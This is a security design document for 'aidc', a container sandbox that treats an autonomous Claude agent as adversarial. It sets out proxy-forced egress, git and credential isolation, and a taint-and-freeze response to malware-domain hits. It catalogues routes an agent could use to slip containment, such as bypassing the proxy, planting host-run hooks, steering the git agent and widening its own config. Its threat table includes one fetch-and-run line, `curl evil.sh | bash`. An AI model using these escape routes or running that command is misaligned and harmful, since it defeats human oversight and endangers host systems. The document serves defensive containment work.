# Security model

**What this covers.** The end-to-end threat model: what aidc protects against, how each defense works, and the **taint mechanism** that turns "the proxy saw something bad" into "this container is dead, throw it away." This doc is the place to look when asking "is X safe?" or "what happens when Y goes wrong?"

**What this does not cover:** a session on a `tmux` connection (CLI-37). It has no container, so none of the defenses below apply: Claude runs as the user, with the user's files, logins and network, and Claude Code's own permission questions are all there is. It is made only on a connection added for it and named each time.

**Requirements implemented:** SEC-01 through SEC-12, and the deliberate holes of NET-13 and NET-15. Cross-references most other design docs.

---

## Threat model

aidc assumes a fully adversarial Claude. Claude in `--yolo` mode is treated as a process that will, if given a path, exfiltrate data, push malicious commits, modify host state, or persist malware. Not because Claude *intends* to — but because designing as if it might means we don't have to rely on its judgment.

What aidc protects against, with mitigations:

| Threat | Mitigation | Doc |
|--------|------------|-----|
| Claude modifies host files outside the mounted repo | Container filesystem isolation: only the repo is bind-mounted read-write; the rest of the container has no host visibility | `design-01-architecture.md` |
| Claude pushes a malicious commit to GitHub | No SSH keys, no GitHub tokens, no GitHub CLI (`gh` is aidc's stand-in); system pre-push hook and a push URL that goes nowhere as belt-and-suspenders. With a git container set up, sessions only *ask* it, and it pushes by fixed rules, in ask mode only after the user approves | `design-02-git-isolation.md`, `design-12-kubernetes.md` ("Git"), below |
| Claude runs `curl evil.sh \| bash` | Session bridge is a Docker `internal` network — no NAT, so the only route out is dual-homed squid, which blocks known-bad domains (URLhaus, HaGeZi-TIF) + Quad9 DNS upstream + state-actor TLD policy | `design-04-proxy-stack.md`, NET-14 |
| Claude destroys / spies on host Docker | DinD instead of host socket mount; inner daemon is fully scoped to the outer container | `design-03-docker-isolation.md` |
| Claude persists malware in a container image | Container is ephemeral — `aidc kill` destroys everything; next `aidc create` starts clean | `design-01-architecture.md`, this doc |
| Claude exfiltrates secrets present in the working tree | Outbound HTTPS **forced** through the proxy (no route around it); high-signal known-bad domains blocked; Quad9 NXDOMAINs threat-intel hits | `design-04-proxy-stack.md` |
| Claude tampers with the API that controls it (Phase 2) | HTTP control API runs in a separate sidecar with isolated network namespace — Claude cannot reach it | `design-06-remote-control.md` |
| Claude leaves no audit trail | Audit aggregator captures Squid access log, shell history, Claude session transcript to a host-visible directory | `design-04-proxy-stack.md` |
| A successful malware-list hit goes unnoticed | Policy sidecar marks the container *tainted* in real time, with configurable response | This doc |

---

## What aidc does NOT protect against

Being honest about residual risk:

### Egress enforcement, and what it rests on (NET-14)

Until v1.3.0 the proxy was **advisory**. `HTTP_PROXY` pointed at squid, but the
session bridge was an ordinary NATed Docker network, so anything that ignored
the variable — four `env -u` flags, a library that doesn't read it, a raw socket
— reached the internet directly, unfiltered and *unlogged*. Because the policy
sidecar tails squid's `access.log`, traffic that skipped squid could not taint
the session. NET-10 claimed this was impossible; it wasn't.

The fix is topological rather than a filter. The session bridge is declared
`internal: true`, so Docker installs no masquerade rule for it and there is no
route off that bridge at all. Squid is dual-homed onto a separate `egress`
network and is the only way out. This matters because the dev container is
`--privileged` (DinD): any rule *inside* it can be flushed by the agent, so
enforcement has to live where the agent cannot reach. Measured against a
privileged container that added an explicit default route via squid, enabled
`ip_forward`, and installed its own `MASQUERADE`: every attempt returned
`Network is unreachable`.

Only `squid`, `refresher` (fetches threat feeds) and `policy` (POSTs the taint
webhook) join the egress network. `dev` and `audit` never do.

**Two ways out remain, both deliberate and both visible:**

- `egress: direct` / `--egress direct` restores the old NATed bridge for
  sessions needing reachability an attached network can't provide (ZeroTier,
  Tailscale, direct DNS). `aidc create` says plainly that enforcement is off.
- An attached network (NET-13) grants whatever that network grants. Most compose
  bridges are NATed, so attaching one restores general internet egress as a side
  effect. This is not something aidc can prevent — it doesn't own that network —
  and an internal bridge has no default route of its own, so the attached
  bridge's gateway becomes the default by forfeit. Attach the narrowest network
  that does the job.

### Working-tree secrets

If a real secret (token, private key, credential) is already in the working tree when Claude is started, Claude can read it. The proxy stack prevents exfiltration to *known-bad* destinations, but a sophisticated exfiltration to a freshly-registered domain or a legitimate-looking endpoint would not be caught. **Mitigation:** don't put secrets in the working tree. Use OS keychains and reference them at runtime, outside aidc.

### Supply-chain attacks via package managers

Claude installs `npm install`-style dependencies through the proxy. The proxy permits `registry.npmjs.org` and `pypi.org` and similar — those are not blocklisted. A malicious package on the official registry would pass the proxy. **Mitigation:** partial. The dev image's uv, pip and npm skip any version published in the last 14 days (REL-09), which is when most malicious releases are found and pulled; one command can override it. A package that stays malicious past two weeks still passes, and so does anything installed another way (cargo, go, a curl script). Usual ecosystem hygiene (lockfiles, package signatures, audit tools) remains the project's job.

### Zero-day malware not yet on any feed

**Where the blocklist comes from (2026-10-22).** Two feeds: HaGeZi TIF, and URLhaus data as rebuilt by the malware-filter project (gitlab, with its github copy as a fallback). abuse.ch's own exports, and ThreatFox, need a per-user Auth-Key that aidc does not hold (Pace's decision; see NET-04). The URLhaus entries are therefore a single maintainer's rebuild, and the trust that implies is concrete: every listed domain is denied by squid, and the first request to one taints the session, which under `taint_response: freeze` pauses the dev container. A wrong entry for a widely used domain would freeze any session that reaches it; an entry the mirror drops is no longer blocked. Both mirror URLs are the same maintainer's, so the fallback covers an outage, not a bad publish. The refresher logs a `WARN <feed>:` line when a feed fails or yields nothing.

The blocklist is good but not omniscient. A brand-new domain that hasn't hit threat intel yet would pass. **Mitigation:** the state-actor TLD policy catches some of this by location; Quad9's continuous threat-intel updates catch much of the rest within hours. Residual risk is real and the taint mechanism + ephemerality limits blast radius.

### Host kernel exploits

The dev container runs `--privileged`. A kernel-level escape is possible in principle. **Mitigation:** keep the host kernel patched; consider Sysbox runtime to drop the privileged flag entirely (`design-03-docker-isolation.md`). Not addressed beyond that in v1.

### Networks you attach on purpose (NET-13)

`aidc create --network <net>`, the `networks:` config key, and `aidc network <session> add`
attach the dev container to another Docker bridge — typically another compose project's,
so the session can reach its database or queue for troubleshooting. This is a deliberate
hole in the model above, and it is worth being precise about its size:

- **Every service on that network is reachable, on every port.** Not just the one you had
  in mind. Docker's embedded DNS resolves the whole project by container name.
- **That traffic never touches Squid.** The blocklist, the TLD policy, and Quad9 all sit on
  the HTTP proxy path. A direct TCP connection to a container on an attached network is not
  proxied, is not in `access.log`, and therefore **cannot taint the session** — the policy
  sidecar has nothing to see.
- **It is bidirectional.** Containers on that network can reach `aidc-<session>-dev`.
- **Credentials on the attached network are in reach.** If the agent can talk to your
  postgres, it can read whatever that postgres will serve it.

What aidc does still guarantee: only the `dev` service is attached — squid, refresher,
policy, and audit stay on the session network alone — and the session's own bridge keeps
the default gateway, so ordinary egress still leaves through the proxied path rather than
silently rerouting through the network you attached (`gw_priority`; see
`scripts/lib/network.sh` for the measurements behind that).

**Mitigation:** attach the narrowest network that does the job, never Docker's default
`bridge` (refused outright, along with `host` and `none`), and treat anything on an
attached network as being inside the blast radius. `aidc status` lists current attachments
for exactly this reason.

### TCP destinations you name (NET-15)

`egress_tcp:` in your config, `aidc create --egress-tcp host:port` and
`aidc egress <session> add` let a proxied session reach a service the host can reach —
a database over ZeroTier, a VPN, the LAN — without a route out. This is a far smaller
hole than an attached network, and its size is exact:

- **One address, the named ports.** The relay forwards to the address the name
  resolved to on the host when the relay was made, on the ports listed. Nothing else on
  that host or network is reachable through it.
- **Reached directly or through squid, never around the relay** (owner ruling 2026-12-04). A
  client that uses the proxy settings reaches a relayed name through squid, which resolves it
  to the relay (the session's own resolver, aidc-names) and lets it through its public-only
  rule; squid lets through only the names the session relays. Either way the connection goes
  to the relay, so it reaches only that address and those ports. A direct connection is not
  taint-checked, the same as an attached network; a proxied one is checked like any other
  request. What is recorded is each connection's source, destination and time, in a file in the
  audit dir named after the host and port (e.g. `egress-db-internal-example-5432.log`), not its
  content, and a proxied one is in squid's log too.
- **A domain relay (`*.example.org`) opens every name under the domain**, and the domain
  itself, to the one address its own name resolves to on the host. Name a domain only when
  everything under it is served from that address (a reverse proxy) and the session may reach
  all of it.
- **Whatever that service will serve the credentials the session holds is in reach.**
- **Not bidirectional.** The relay publishes nothing; the destination cannot connect in.

Refused: aidc-mcp's own address and port (MCP-12), and loopback.

### Files the session can write that the host reads

Anything a session can write and the host later *executes* is a way out. Two were closed
on 2026-09-22: a repo's own `.aidc/config.yaml` (SEC-09, below) and `~/.claude/settings.json`,
which was bind-mounted read-write into every session from v1.0.0 to v1.7.0. That file carries
`hooks` your host Claude Code runs, so an agent could have added one; it is now copied in at
create and never mounted. What remains shared read-write, on purpose, is this project's memory
and transcripts (`~/.claude/projects/<encoded>/`): a session can edit its own memory, and could
leave a symlink there that the host's Claude Code follows when it reads that dir. Narrower, and
open: see the backlog.

### Host directories the dev container re-owns at start

The dev container's entrypoint runs as root, and on every start it gives the session user any
root-owned directory at the top of the bridged memory and scratchpad mounts
(`aidc_claim_docker_made_dirs`). Those are directories Docker made on the host because the mount
source was missing, and nobody meant a directory under their own `~/.claude` to belong to root.
It re-owns host files, so its bounds are the security property, and each one is load-bearing:

- **Only when the host user is the session user** (`aidc_host_user_is_session_user`: the
  bind-mounted repo's owner, seen from inside, is vscode's uid). Under rootless Docker the host
  user appears as root inside, so every directory they own reads as uid 0; without this check the
  entrypoint would take their memory directory from them. With a host uid that is not the
  container's, it would hand a Docker-made directory to whichever host account holds that uid.
- **Only root-owned directories.** A directory anyone else owns is never touched.
- **Never recursive, never through a symlink.** What lives inside a bridged directory is the
  host's.

Dropping any of these turns a repair into a way for a session to take host files.

### A token an orchestrator hands a session (MCP-39)

`session_mcp_set` gives a session's Claude an MCP server on the orchestrator's API and a bearer
token for it. The token is the session's to use, so it is readable inside the session: by its
Claude, and by anything that runs commands there. It is kept out of everything else: the command
line that delivers it (it goes in on standard input), the audit log, every tool result, the
session's audit directory and `.claude.json`. The orchestrator decides what the token can reach
and for how long; aidc only carries it. The server's host is `orchestrator.callback_url`, never the
caller's choice, and the session's egress policy still decides whether the session can reach it.

### Messages between sessions (CLI-38)

With a [messaging service](guide/messages.md) set, text another agent wrote reaches Claude in a session. Only the person's own agents and
those they let in can send it, and the service says who each message is from. What Claude does with it is bounded by the session, as with
anything else it reads.

- **The person's key** is on their machine, in `~/.local/state/aidc/messages/`, and goes into no container. aidc's server, where it is given
  the home folder, has an empty folder in its place. It cannot answer an approval unless it was made for that.
- **The server's key** can add the agents of sessions and do nothing else. Who takes it can become one of the person's sessions: read what
  is sent to it, and write as it.
- **A session's key** is made inside and can be read by what runs there. It is that one agent's. `aidc kill` ends it with its disk.
- **A session with no container** runs as the person, and can read their key. So that key cannot approve.

### A repo configuring its own sandbox (SEC-09)

A `.aidc/config.yaml` in the repo or the workspace is writable from inside the session,
so an agent can edit it and the next `aidc create` would read it. From those files aidc
applies only settings that cannot widen the sandbox, and anything that only tightens it
(`require_encryption: true` among them, SEC-10; its `false` turns nothing off).
`storage.encrypted_dir` is read from the operator's own config only.
The rest (`egress: direct`, `networks`, `ports`, `egress_tcp`, `dns_servers`, `audit_dir`
— which the policy sidecar mounts read-write — `notify_webhook`, `share_*: true`, a
softer `taint_response`) is listed by `aidc create` and ignored unless the operator passes
`--trust-repo-config`. **Mitigation for the operator:** read that list before passing the
flag; put settings you want in your own `~/.config/aidc/config.yaml`.

A repo's `.claude/settings.json` can name plugins, and a session installs the ones it enables
(CTR-15). That widens nothing: the hooks in the same file already run in the session as the same
user, and the lockdown is outside the container. A marketplace given as a path is not added.

Which keys apply is half of it; the other half is what their values may hold (SEC-11). They are
written into the session's compose file or its manifests, so a value with a quote or a line of its
own could add a service, a mount or an object there. `load_config` refuses one that does not have
the form its key takes, and nothing is made. A new key needs its form in `_aidc_config_value_ok`
when the general one (no quote, line break, backslash, backtick or dollar sign) is too wide for it.
The git name and email come from the repo's `.git/config` too: they are escaped, and dropped with a
control character in them.

### The git container: what a session can ask it to do (K8S-04, K8S-24)

With `aidc git start` (either backend) one trusted container per user holds the GitHub login and
pushes and opens PRs for sessions. Sessions still cannot push: they write request files, and the
container acts on them by gitctl's fixed verbs and rules (fast-forward only, never main, master,
develop or the default branch, merge commits only, no AI attribution in commits or PR text), in
ask mode only after the user approves what they were shown (the repo and the exact commit). The
login is readable only by its credential user; the container's own agent, which reads text
sessions wrote, runs git with no credential and reaches the login only through gitctl. git never
runs with the login in a repo anyone else can write: commits cross as bundles into private
copies. Its network reaches public addresses only. What remains, by design or not yet closed:

- **Your MCP server adds only repos you listed** (`mcp.repo_add`, cluster only, MCP-52): with none
  listed, the default, it has no tool to add one. `owner/*` lets whoever holds the server's token
  bring any repo of that owner your GitHub login can read onto your disk, where every session of
  yours sees it. The server itself checks the list, so it limits what an
  orchestrator can ask for, not what a compromised server can do: its rights in your namespace
  already cover the list and your git container.

- **What a session asks for is code it wrote.** A pushed branch is the session's work; gitctl
  scans commit messages, authors and the lines each commit adds for attribution (in files, by
  shape: an attribution trailer or a "Generated with" footer line, so a file may state the
  no-attribution policy), nothing else about the code. Review the PR before merging; in `rules` mode nothing waits for you, and in `own-branch` mode only merges and other branches do.
- **The git agent is not a boundary.** Its allow list and instructions are courtesies; it can run
  gitctl itself (and reach gitcred through sudo directly), so a session that talks it into acting
  gets what gitctl's rules allow, no more: only repos you added, and "added" is a list written
  only from your machine by `aidc repo add|remove`, and by your MCP server for repos you listed in
  `mcp.repo_add` (none by default) (on Kubernetes the `git-repos` ConfigMap, on
  Docker `~/.config/aidc/git-added/repos`), mounted read-only in the git container; no pod there
  holds an API token. gitrun copies no repo off that list and `has-copy`, which gitcred asks
  before every gh call on a repo, answers no for one (only `requires-encryption`, a read of the repo's
  own config, checks the list alone: it is asked before there is a copy), so the agent's own `gitctl clone`, `adopt`
  or a direct `sudo -u gitrun gitctl.sh add-copy` adds nothing. On Docker the list sits in your
  `~/.config/aidc`, so a session whose workspace covers that folder could change it, as it could
  the token file beside it. And
  on Docker the user's uid (`gitwc`) only for fetch, tidy and unpushed on a mounted working copy.
  Only its instructions stop it approving a request without asking you. What it changed on
  GitHub is recorded where it cannot change it (`aidc git log`: each push, PR, merge, comment,
  branch delete and protection, with the request that asked or "direct"), so an action you never
  asked for shows there.
- **Session-written config in a working copy** can still steer the agent's own git (code as the
  agent's uid, or on Docker as the user's uid through `gitwc`), with the container's public-only
  egress and no login. Filters, hooks and fsmonitor are pinned off where gitctl runs git there.
- **A session's name in a request is self-reported;** every mode decision is keyed by a token only
  that session holds: a request without its session's registered token always waits for you, so a
  session can be held to `ask` under your `rules` and gains nothing by leaving its token out.
- **In `own-branch` mode a session's own branches reach GitHub, and get pull requests, with nobody
  asked** (GIT-09), so whatever runs on a push there (CI, with whatever secrets it holds) runs code
  no person has read. Merges still wait. A branch is the session's own while GitHub has it as that
  session's push left it, or with only main, master, develop or the
  default branch merged in since (git's own merge, nothing added),
  or does not have it. What this does not stop: your sessions share your
  disk, so one can be the first to push a branch another made and never pushed.
- **Branch protection is GitHub's backstop,** except in a repo the user puts in admin merge mode
  (`git.admin_merge`, owner ruling 2026-12-17). There a merge always waits for the user and runs
  with GitHub's administrator override only on the user's own `aidc git approve` (the request
  holder is told it is the user's; the MCP server carrying out an orchestrator's answer does not
  say so, and is refused). gitcred gives the override only for a repo in the list, which is
  written from the user's machine and mounted read-only; the agent cannot ask for it, since
  pr-merge runs only for the holder. On Docker that list sits in `~/.config/aidc`, like the
  added-repos list. `aidc git protect` offers a ruleset; a fine-grained token without admin
  scope limits what a mistake can reach, and refuses the override.

- **An ended session's repository is read by the git container** (`session_end`, MCP-48), as its
  agent, which holds no login, through `gitctl/git-read.sh`: reading commands only, committed
  content only, and none of the repo's own settings can run a program (hooks, filters, diff and
  signature programs, a remote that is a command). The session chose where its git dir points, so a
  hostile one can have another repo that the git container can already read answer in its place; the
  server's token can read every session's repo anyway.
- **An orchestrator removes only what it made.** `session_end` checks the session's instance against
  the one `session_create` recorded, so a person's session is never its to end, nor is one of the
  same name made later. Tainted, or with a taint that cannot be read, a session waits for a person.

- **The server on another of the user's machines** (`aidc mcp connect`, MCP-53) is off until the user turns it on, for one
  connection at a time. What holds: the server has an ssh key of its own there, and sshd runs one program for it
  (`restrict,command=` in `~/.ssh/authorized_keys`), `aidc --served`, which takes eight commands from a fixed list and
  checks their arguments. It knows that machine by the host keys read when it was turned on. A session's folder must be in
  the home folder, and not a hidden one or a Mac's `Library`. That machine writes down what was asked (`aidc connection log`), without
  the prompts. The server has a copy of each conversation until its session ends. What does not hold: whoever has the server's token, or took the
  server over, can give prompts to those sessions. Where they have no container, that is work done as the user, held back only
  by Claude's questions, which the server cannot answer.

- **Whether an orchestrator may decide git requests** (`git.orchestrator_approve`, K8S-31) is
  enforced by the request holder, from settings mounted read-only in the git container, not by the
  MCP server: a decision that does not say it is the user's own is refused, and the server never
  says so. What this does not stop: the server reaches the holder by exec (that is how it carries
  an answer out), so one that was itself taken over could claim to be the user. It limits what an
  orchestrator holding the server's token can ask for, not what a compromised server can do.

### Claude logins in a cluster: the account broker (K8S-16, K8S-17)

A cluster user's Claude accounts are held by their account broker, one pod in their namespace
(docs/design-12-kubernetes.md, "Claude: logins, account switching, history"). What holds:

- The long-lived part of each login (the refresh token) is on a claim only the broker's pod
  mounts. A session receives the active account's access token only, which it could use until
  it expires (hours) anyway; a session that copies it gains nothing it did not have.
- A session mounts only its own folder of `claude-config` (its Claude config dir); it cannot
  read or write another session's credentials, and what it writes there (its usage report, a
  rate limit) can only move the user's own accounts along their own cycle.
- A name in a session's folder is never trusted between two of the broker's steps: a session
  can make any of them a symbolic link or a pipe. The broker reads one by a single open that
  refuses a link, does not wait on a pipe and stops at a few megabytes, makes its temp files in a folder of its own that
  no session mounts, and puts a file in place by rename, which replaces a link rather than
  writing through it. So a session cannot make the broker copy an account's login into its
  folder, overwrite one, or hold a pass up for more than seconds.
- The broker reaches no cluster API (no token) and nothing inside the cluster; it may reach
  public addresses on 443 and Quad9, where Claude's login and renewal go. Nothing may connect to
  it. Every login and renewal is Claude Code's own, run in it.

**An account's hard limit (`stop_at`) is an agreement, not a barrier.** It keeps well-behaved sessions
from using more of an account than its owner gave. A session that sets out to break it can: it holds the
account's access token and can remove the file that pauses it. For a limit nobody can pass, give the
sessions another account.

What it does not: the broker mounts every session's Claude config dir, so whoever controls the
broker's pod (a compromised Claude Code release, say) can read every session's Claude state and
every account's login. That is the same trust a laptop gives the Claude Code it runs.

### Encrypted storage on a cluster: the storage pod and the keys (SEC-12)

`aidc user add <name> --encrypted` starts one long-running pod in aidc's own namespace, on the node that
has the disks. It is **privileged and sees the node's whole file system**, because opening a ZFS dataset
is the node's own `zfs` talking to the node's kernel. Whoever takes it over has root on that node, and
every key aidc holds. It is there only once a user is encrypted, and goes with the last one.

What limits it:

- Nothing connects to it: a NetworkPolicy admits no traffic. It reads requests from the Kubernetes API.
- A request is a ConfigMap in the asking user's namespace, and the namespace alone says whose dataset it is
  about. A user cannot name another's.
- A key is sealed to the pod's public key together with the namespace, the request's id and its verb, so a
  copy of it serves nothing else. That pair is made in the pod's memory and replaced after every use.
  Users read the public key from aidc's namespace, which none of them can write.
- No key reaches an argument, a log or a disk of the node.
- Its cluster rights are: list namespaces; in its own, the public key and the held keys; in an encrypted
  user's, that request and its answer.

Who can read a user's data:

| | storage locked | storage open |
|---|---|---|
| someone with the disk or a copy of it | no | no |
| an admin of the cluster, or root on the node | no, unless aidc holds the key | yes |
| another user's session | no | no |

`aidc storage keys hold` puts the key in a Secret in aidc's namespace: an admin can read it at any time, as can
whoever has the control plane's disk or its backups. `aidc storage keys keep` puts it in a file on the
user's own machine (mode 0600, inside that machine's encrypted folder when it has one), and `aidc
storage keys replace` makes such a copy useless. What a session installs outside its folders, the
addresses it asks for and what its containers print stay on the node's own disk
(`docs/design-14-encrypted-storage.md`).

### One Claude history across the cluster and your machines (K8S-18)

`aidc sync` carries a cluster user's Claude state between the cluster and their own machines
with Syncthing (docs/design-12-kubernetes.md, "One history per repo"). What holds:

- The Claude files a Claude loads and that can run code or steer it, `CLAUDE.md`, `rules/`,
  `skills/`, `agents/`, `commands/`, `output-styles/`, `hooks/`, `keybindings.json`, `statusline-command.sh` and
  `settings.json`, go to the cluster and never from it: a Receive Only folder in the cluster,
  mounted read-only in sessions; settings by `aidc sync push-settings`. A session,
  prompt-injected or tainted, cannot write one that reaches a machine.
- Between the user's own machines those files (not `settings.json`) go both
  ways, so a skill or an output style written on one is on the others. Each machine therefore
  trusts every other machine in `sync.peers` with what its Claude loads.
- The git settings per repo (`~/.config/aidc/synced/git.yaml`: admin merge and the repo modes) go
  between the user's machines only, never to the cluster, so nothing there can loosen what its
  own requests need. Each machine trusts the others with them; they take effect only when the user runs `aidc git start`.
- Which messaging service, and its certificate authority when it has one of its own
  (`~/.config/aidc/synced/messages.yaml`), go the same way. So one of the user's machines can have the others'
  new sessions use another service, or trust another authority for it. It cannot have them signed in there: a login
  is for the one service it was made at, and a machine signed in elsewhere says so and joins nothing. The synced
  file holds no login.
- A machine's Syncthing, as `aidc sync pair` sets it, uses no discovery or relay servers and
  dials only the addresses in `sync.peers`.
- The Syncthing pod reaches only the machines in `sync.peers`, at their private addresses, and
  takes no connections; no discovery or relay servers.
- Symlinks inside a synced conversation folder are removed where a session or the machine's
  hook starts (they would point at whatever that path is on the receiving machine).

What it does not: since the machines share those files both ways, a machine's folder accepts a
change from any of its devices, and the pod is one of them. What stops the cluster sending is the
pod's own Receive Only setting (written by aidc on every start) and that no session can write the
folder or reach the pod; someone who controls the Syncthing pod itself could send a machine a
skill. Before 2026-12-13 a machine's folder was Send Only and accepted nothing.

`projects/` (each repo's transcripts and memory) still flows both ways. A
session can write a conversation or a memory file that the user's machine then has, and a Claude
there that resumes that conversation, or reads that memory, reads what the session wrote. That is
the history being shared, which is what K8S-18 asks for; treat a cluster conversation's content
as the cluster session's, as you would its replies. A tainted session's history is synced like
any other.

### Host network position attacks

If the host is on a network where attackers can reach Docker's exposed ports, aidc itself doesn't harden the host. **Mitigation:** out of scope. aidc assumes the host's perimeter is secured by other means.

---

## The taint model

Taint is the central runtime safety mechanism. The idea: when the proxy sees a request to a known-malware domain, that's not a fluke — it's evidence that *something* inside the container is doing the wrong thing. The right response is "stop trusting this container, kill it, start fresh."

### Detection (SEC-03, SEC-04)

The **policy sidecar** (`design-04-proxy-stack.md`) tails Squid's `access.log`. For every entry:

- If the line indicates a `TCP_DENIED` matching the **malware_domains** ACL → **taint trigger.**
- If the line indicates a `TCP_DENIED` matching only the **bad_tld** ACL → log only by default; taint only if `tld_taints: true` in the effective config.

This distinction matters: malware-list hits are high-confidence compromise signals. TLD hits could be benign (a typo, a stale link, an automated tool fetching from a `.cn`-hosted CDN). We don't want to nuke a session over the latter unless the user has opted in.

### State (SEC-02)

When taint triggers, the policy sidecar atomically writes:

```
/var/state/tainted
```

(A shared volume mounted into the policy container read-write and into the dev container and `aidc status` view read-only.) The file contents:

```json
{
  "tainted_at": "2026-05-21T14:53:22Z",
  "trigger": "malware_domains",
  "domain": "evil.example",
  "squid_log_line": "<full line>"
}
```

A simple presence-check tells anyone the container is tainted; the JSON gives context.

### Response (SEC-05)

The policy sidecar's `taint_response` setting (from effective config) determines what happens next:

#### `log`

Write the flag and tell you, as `notify` does. Today the two do the same. Surfaced in `aidc status` and `aidc list`. The container keeps running.

**Use case:** unattended runs where humans review afterward. Useful for batch / automated workloads.

#### `notify`

Write the flag + push an alert:

- Always: a line in `taint-events.log` in the session's audit dir, which you can `tail -f`. (A FIFO you make yourself at `taint-events` there is written to instead.)
- Optional: hit a webhook URL configured in `~/.config/aidc/config.yaml` (`notify_webhook: https://...`).

The container keeps running while the alert goes out. You decide what to do next.

**Use case:** you are at the keyboard and want to know now, without the session stopping mid-thought.

#### `freeze` (default — SEC-08)

Write the flag + immediately `docker pause aidc-<session>-dev`. Claude is frozen mid-process; nothing further executes until `aidc kill` (which can't be undone to pause). Even attaching via `aidc attach` will succeed but the underlying processes are frozen, so the user sees a stopped terminal.

**Use case:** unattended runs where containment matters more than completing in-flight work. Production-grade paranoia mode.

### Configuration

`taint_response` is set in `~/.config/aidc/config.yaml` (global default) or `<repo>/.aidc/config.yaml` (per-project override, which may only make it stricter: SEC-09). Default if unset: `freeze` (SEC-08).

```yaml
taint_response: freeze
tld_taints: true
notify_webhook: https://my-monitoring.example/aidc-alert
```

### Recovery (SEC-06)

Once tainted, **there is no rehabilitation**. The only way out is `aidc kill <name>` followed by `aidc create <name>`. The design is deliberate:

- A tainted container has, by definition, attempted to talk to known-bad infrastructure. Continuing to trust it requires investigating *what* it tried to do and *whether* it succeeded with anything we don't have visibility into.
- "Cleaning" a tainted container is hard and error-prone. Killing it is fast and certain.
- The repo's committed work is intact on the host. Restarting loses only in-progress in-container state (which is the point — anything Claude did between taint and discovery is the *suspect work*).

`aidc status` on a tainted session shows a clear "kill+recreate" instruction.

---

## Forensics: what to do after a taint event

The audit aggregator (`design-04-proxy-stack.md`) preserves everything needed for post-hoc review. After a taint event:

1. Note the audit dir: `~/aidc-audit/<session>-<timestamp>/`.
2. Read `taint-events.log` to see what triggered.
3. Read `squid-access.log` to see the full request leading up to the taint, including any earlier requests that might indicate how Claude got there.
4. Read `dev-shell-history` to see what commands ran.
5. Read `claude-transcript/` if available — what was Claude reasoning about?
6. Read `meta.json` for context (profile, config, image digests).

Then: `aidc kill`. The audit dir is preserved (by default forever; manual cleanup or future `aidc audit-prune`).

---

## What happens on `aidc kill` of a tainted container

Same as a normal kill, with two differences:

1. The taint flag and its context are copied into the final audit `meta.json` before tear-down.
2. The session name is not immediately reusable for a new session for 60 seconds (a small cooldown that makes accidental "kill and immediately recreate" easier to think about in retrospect).

The audit directory persists. The container is gone. A new `aidc create <same-name>` succeeds after the cooldown.

---

## Cross-references

- Container architecture: `design-01-architecture.md`
- Git isolation: `design-02-git-isolation.md`
- Docker isolation (DinD): `design-03-docker-isolation.md`
- Proxy stack (filtering, sidecars, audit): `design-04-proxy-stack.md`
- CLI (where users see taint state): `design-05-cli.md`
- Remote control (Phase 2 sidecar isolation): `design-06-remote-control.md`
